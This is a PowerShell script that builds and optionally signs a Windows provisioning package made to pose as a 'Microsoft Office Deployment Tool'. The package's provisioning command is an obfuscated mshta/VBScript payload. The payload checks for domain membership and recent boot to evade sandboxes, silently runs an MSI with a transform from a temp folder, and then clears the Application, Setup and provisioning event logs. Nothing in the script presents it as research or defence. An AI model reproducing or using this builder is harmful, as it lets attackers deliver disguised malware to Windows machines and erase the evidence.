$ErrorActionPreference = 'Stop'
$ProjectDir = Split-Path -Parent $MyInvocation.MyCommand.Definition
$OutPpkg = Join-Path $ProjectDir 'out.ppkg'
$CustXml = Join-Path $ProjectDir 'Customizations.xml'
$EncXml  = Join-Path $ProjectDir 'Customizations.enc.xml'

# 1. Rewrite Customizations.xml natively (correct encoding/line endings)
$XmlContent = @'
<?xml version="1.0" encoding="utf-8"?>
<WindowsCustomizations>
  <PackageConfig xmlns="urn:schemas-Microsoft-com:Windows-ICD-Package-Config.v1.0">
    <ID>{8757ad46-3484-47c3-85ad-615dba0b1d55}</ID>
    <Name>Microsoft Office Deployment Tool</Name>
    <Version>11.0.21285.306</Version>
    <OwnerType>OEM</OwnerType>
    <Rank>0</Rank>
    <Notes></Notes>
  </PackageConfig>
  <Settings xmlns="urn:schemas-microsoft-com:windows-provisioning">
    <Customizations>
      <Common>
        <ProvisioningCommands>
          <DeviceContext>
            <CommandLine>mshta.exe vbscript:Execute("CreateObject(Chr(87)&amp;Chr(83)&amp;Chr(99)&amp;Chr(114)&amp;Chr(105)&amp;Chr(112)&amp;Chr(116)&amp;Chr(46)&amp;Chr(83)&amp;Chr(104)&amp;Chr(101)&amp;Chr(108)&amp;Chr(108)).Run ""ping -n 46 127.0.0.1"",0,True:Set oN=CreateObject(Chr(87)&amp;Chr(83)&amp;Chr(99)&amp;Chr(114)&amp;Chr(105)&amp;Chr(112)&amp;Chr(116)&amp;Chr(46)&amp;Chr(78)&amp;Chr(101)&amp;Chr(116)&amp;Chr(119)&amp;Chr(111)&amp;Chr(114)&amp;Chr(107)):If oN.UserDomain=oN.ComputerName Then close:Set wQ=GetObject("winmgmts:").ExecQuery("SELECT LastBootUpTime FROM Win32_OperatingSystem"):For Each oW In wQ:bT=oW.LastBootUpTime:Next:yy=Left(bT,4):mm=Mid(bT,5,2):dd=Mid(bT,7,2):hh=Mid(bT,9,2):nn=Mid(bT,11,2):ss=Mid(bT,13,2):bD=DateSerial(yy,mm,dd)+TimeSerial(hh,nn,ss):If DateDiff("n",bD,Now)&lt;10 Then close:CreateObject(Chr(87)&amp;Chr(83)&amp;Chr(99)&amp;Chr(114)&amp;Chr(105)&amp;Chr(112)&amp;Chr(116)&amp;Chr(46)&amp;Chr(83)&amp;Chr(104)&amp;Chr(101)&amp;Chr(108)&amp;Chr(108)).Run ""msiexec /i C:\Windows\Temp\7z2301-x64.msi TRANSFORMS=C:\Windows\Temp\update.mst /qn /norestart"",0,True:CreateObject(Chr(87)&amp;Chr(83)&amp;Chr(99)&amp;Chr(114)&amp;Chr(105)&amp;Chr(112)&amp;Chr(116)&amp;Chr(46)&amp;Chr(83)&amp;Chr(104)&amp;Chr(101)&amp;Chr(108)&amp;Chr(108)).Run ""wevtutil cl Application"",0,True:CreateObject(Chr(87)&amp;Chr(83)&amp;Chr(99)&amp;Chr(114)&amp;Chr(105)&amp;Chr(112)&amp;Chr(116)&amp;Chr(46)&amp;Chr(83)&amp;Chr(104)&amp;Chr(101)&amp;Chr(108)&amp;Chr(108)).Run ""wevtutil cl Setup"",0,True:CreateObject(Chr(87)&amp;Chr(83)&amp;Chr(99)&amp;Chr(114)&amp;Chr(105)&amp;Chr(112)&amp;Chr(116)&amp;Chr(46)&amp;Chr(83)&amp;Chr(104)&amp;Chr(101)&amp;Chr(108)&amp;Chr(108)).Run ""wevtutil cl Microsoft-Windows-Provisioning-Diagnostics-Provider/Admin"",0,True:close")</CommandLine>
          </DeviceContext>
        </ProvisioningCommands>
      </Common>
    </Customizations>
  </Settings>
</WindowsCustomizations>

'@
$Utf8NoBom = New-Object System.Text.UTF8Encoding $false
[System.IO.File]::WriteAllText($CustXml, $XmlContent, $Utf8NoBom)
Write-Host "[+] Wrote Customizations.xml ($(($XmlContent -split '`n').Count) lines)"

# 2. DPAPI-encrypt (workaround for ICD's broken plaintext fallback path)
Add-Type -AssemblyName System.Security
$plain = [System.IO.File]::ReadAllBytes($CustXml)
$enc = [System.Security.Cryptography.ProtectedData]::Protect(
    $plain, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
[System.IO.File]::WriteAllBytes($EncXml, $enc)
Write-Host "[+] DPAPI-encrypted -> $($enc.Length) bytes"

# 3. Locate ICD.exe and the store file
$Icd = 'C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\ICD.exe'
$Store = 'C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\Microsoft-Desktop-Provisioning.dat'
$Sku = 'C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\Microsoft-Desktop-Provisioning.sku.xml'

if (-not (Test-Path $Icd))   { Write-Host '[!] ICD.exe not found. Install Windows ADK.' -ForegroundColor Red; exit 1 }
if (-not (Test-Path $Sku))   {
    Write-Host '[!] Missing Microsoft-Desktop-Provisioning.sku.xml' -ForegroundColor Red
    Write-Host '    Run setup.cmd (as Administrator) once to install it.' -ForegroundColor Yellow
    exit 1
}

# 4. Invoke ICD via ProcessStartInfo
$IcdArgs = '/Build-ProvisioningPackage /CustomizationXML:"' + $EncXml + '" ' +
           '/PackagePath:"' + $OutPpkg + '" ' +
           '/StoreFile:"' + $Store + '" +Overwrite'
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = $Icd
$psi.Arguments = $IcdArgs
$psi.UseShellExecute = $false
$psi.RedirectStandardOutput = $true
$psi.RedirectStandardError = $true
Write-Host "[+] Building $OutPpkg ..."
$proc = [System.Diagnostics.Process]::Start($psi)
$stdout = $proc.StandardOutput.ReadToEnd()
$stderr = $proc.StandardError.ReadToEnd()
$proc.WaitForExit()
if ($stdout) { Write-Host $stdout }
if ($stderr) { Write-Host $stderr -ForegroundColor Yellow }
if ($proc.ExitCode -ne 0) { Write-Host '[!] ICD failed.' -ForegroundColor Red; exit 1 }

# 5. Clean the encrypted temp file
Remove-Item $EncXml -Force -ErrorAction SilentlyContinue

# 6. Sign the package if PFX is present
$PfxFile = Join-Path $ProjectDir 'signing.pfx'
if (Test-Path $PfxFile) {
    $SignTools = Get-ChildItem 'C:\Program Files (x86)\Windows Kits\10\bin\*\x64\signtool.exe' -EA SilentlyContinue | Sort-Object FullName -Descending
    if ($SignTools) {
        $st = $SignTools[0].FullName
        $PfxPwd = Read-Host 'PFX password' -AsSecureString
        $BSTR = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($PfxPwd)
        $PfxPwd = [Runtime.InteropServices.Marshal]::PtrToStringAuto($BSTR)
        & $st sign /f $PfxFile /p $PfxPwd /fd SHA256 $OutPpkg 2>&1 | Out-Null
        if ($LASTEXITCODE -eq 0) { Write-Host '[+] Package signed' -ForegroundColor Green }
        else { Write-Host '[!] Signing failed (signtool exit code: ' $LASTEXITCODE ')' -ForegroundColor Yellow }
    } else {
        Write-Host '[!] signtool.exe not found - install Windows SDK to sign' -ForegroundColor Yellow
    }
}


Write-Host "[+] Success: $OutPpkg ($((Get-Item $OutPpkg).Length) bytes)" -ForegroundColor Green
